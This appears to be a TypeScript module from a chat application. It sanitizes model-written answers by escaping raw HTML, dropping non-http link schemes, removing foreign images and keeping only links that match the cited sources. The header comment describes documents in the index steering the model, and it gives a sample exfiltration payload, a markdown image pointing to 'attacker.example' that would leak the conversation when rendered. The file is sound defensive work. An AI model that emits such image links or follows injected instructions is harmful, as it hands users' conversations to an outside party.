/**
 * What a model-written answer may put on the page. The answer is untrusted text: a document in
 * the index can steer the model, so the answer must not carry markup or links of its own.
 *
 * Two layers:
 *
 *   - `answerMarkupExtension`, registered on the chat page's marked (provideChatMarkdown):
 *       - raw HTML in the answer (`html` tokens, block and inline) is rendered as text, and so is
 *         the text marked would pass through unescaped between raw `<code>`, `<pre>` or `<kbd>`
 *         tags. Only three exact inline shapes pass: the opening tag of a citation chip as
 *         swapCitationMarkers writes it (citation-markers.util.ts), the `</a>` that closes it,
 *         and a bare `<br>`, which cannot carry an attribute;
 *       - a link survives only when it is relative to this origin (`/api/media/…`, `#…`) or an
 *         http(s) URL. Any other scheme (`file:`, `search-ms:`, `ms-word:`, `data:`, `mailto:`,
 *         `javascript:`, a UNC path) is rendered as its text;
 *       - an image survives only when it is the gateway's own media route on this origin
 *         (`/api/media/…`). Any other image, on another host above all, is rendered as its alt
 *         text: `![](https://attacker.example/?q=…)` would hand the conversation to whoever
 *         the answer names the moment it renders. (The app's image strip and lightbox show
 *         SnippetImage records, not images from the answer text.)
 *   - `gateAnswerLinks`, run by MessageComponent on the rendered DOM of one answer, where the
 *     turn's sources are known: an http(s) link stays a link only when its URL is one of the
 *     sources (`sourceUrls`), and a citation chip only when it is one the app made for this
 *     answer. Everything else becomes its text. It drops images the same way as the renderer,
 *     a second layer.
 *
 * Angular's DomSanitizer still runs after marked, as before.
 */

import type { Snippet } from '@polder-ai/shared-types';
import type { MarkedExtension, Tokens } from 'marked';

/** The opening tag of a citation chip, exactly as swapCitationMarkers writes it. */
const CHIP_OPEN =
  /^<a class="pl-citation-marker" href="#cite-(?:id-[A-Za-z0-9-]{1,200}|idx-\d{1,9})" role="button" aria-label="[^"<>]*" title="[^"<>]*">$/;
const CHIP_CLOSE = '</a>';
const LINE_BREAK = /^<br\s*\/?>$/i;

/** `text` as HTML text: every character that could start markup or end an attribute escaped. */
export function escapeHtml(text: string): string {
  return text
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}

/** Any origin works as the base: only "does it stay on the base's origin" is asked. */
const RELATIVE_BASE = 'https://relative.invalid/chat/';
const RELATIVE_ORIGIN = 'https://relative.invalid';

/**
 * True for a link on this origin: an absolute path (`/api/media/…`, not `//host` or `/\host`,
 * which browsers read as another host) or a fragment, that also resolves to this origin.
 */
export function isSameOriginRelative(href: string): boolean {
  if (!/^(?:\/(?![/\\])|#)/.test(href)) {
    return false;
  }
  try {
    return new URL(href, RELATIVE_BASE).origin === RELATIVE_ORIGIN;
  } catch {
    return false;
  }
}

/** `href` normalized, when it is an absolute http(s) URL; else null. */
export function httpUrl(href: string): string | null {
  try {
    const url = new URL(href);
    return url.protocol === 'http:' || url.protocol === 'https:' ? url.href : null;
  } catch {
    return null;
  }
}

/** True for the gateway's media route on this origin (`/api/media/…`, after `..` is resolved). */
export function isMediaPath(href: string): boolean {
  if (!isSameOriginRelative(href) || href.startsWith('#')) {
    return false;
  }
  try {
    return new URL(href, RELATIVE_BASE).pathname.startsWith('/api/media/');
  } catch {
    return false;
  }
}

/** The http(s) URLs of a turn's sources: each snippet's url and its images' source links. */
export function answerSourceUrls(snippets: readonly Snippet[] | undefined): ReadonlySet<string> {
  const urls = new Set<string>();
  for (const snippet of snippets ?? []) {
    for (const raw of [snippet.url, ...(snippet.images ?? []).map((i) => i.sourceUrl)]) {
      const url = raw ? httpUrl(raw) : null;
      if (url !== null) {
        urls.add(url);
      }
    }
  }
  return urls;
}

/** marked extension of the chat page: see the top of this file. */
export const answerMarkupExtension: MarkedExtension = {
  renderer: {
    html(token: Tokens.HTML | Tokens.Tag): string | false {
      const text = token.text;
      if (!token.block && (CHIP_OPEN.test(text) || text === CHIP_CLOSE || LINE_BREAK.test(text))) {
        return false;
      }
      return escapeHtml(text);
    },
    text(token: Tokens.Text | Tokens.Escape): string | false {
      // Text marked leaves raw (between raw <code>, <pre>, <kbd> or <script> tags).
      if (token.type === 'text' && token.escaped === true && !token.tokens) {
        return escapeHtml(token.text);
      }
      return false;
    },
    link(token: Tokens.Link): string | false {
      if (isSameOriginRelative(token.href) || httpUrl(token.href) !== null) {
        return false;
      }
      return this.parser.parseInline(token.tokens);
    },
    image(token: Tokens.Image): string | false {
      if (isMediaPath(token.href)) {
        return false;
      }
      // The alt text, as marked's own renderer writes it into the alt attribute.
      const alt = token.tokens
        ? this.parser.parseInline(token.tokens, this.parser.textRenderer)
        : token.text;
      return escapeHtml(alt);
    },
  },
};

/** What gateAnswerLinks did. */
export interface LinkGateResult {
  /** An http(s) link was turned into text: a later source list may allow it. */
  blockedHttp: boolean;
}

/**
 * Turns every link under `root` that the answer may not keep into its content: see the top of
 * this file. `ownChip` says whether a citation chip is one the app made for this answer.
 */
export function gateAnswerLinks(
  root: ParentNode,
  sourceUrls: ReadonlySet<string>,
  ownChip: (chip: HTMLAnchorElement) => boolean,
): LinkGateResult {
  let blockedHttp = false;
  for (const link of Array.from(root.querySelectorAll('a'))) {
    if (link.classList.contains('pl-citation-marker')) {
      if (!ownChip(link)) {
        link.replaceWith(...Array.from(link.childNodes));
      }
      continue;
    }
    const href = link.getAttribute('href') ?? '';
    if (isSameOriginRelative(href)) {
      continue;
    }
    const url = httpUrl(href);
    if (url !== null && sourceUrls.has(url)) {
      continue;
    }
    blockedHttp ||= url !== null;
    link.replaceWith(...Array.from(link.childNodes));
  }
  // A second layer only: the browser requests an image as soon as it is parsed, before this
  // runs, so the renderer above is what keeps foreign images from loading.
  for (const image of Array.from(root.querySelectorAll('img'))) {
    if (!isMediaPath(image.getAttribute('src') ?? '')) {
      image.replaceWith(image.ownerDocument.createTextNode(image.getAttribute('alt') ?? ''));
    }
  }
  return { blockedHttp };
}
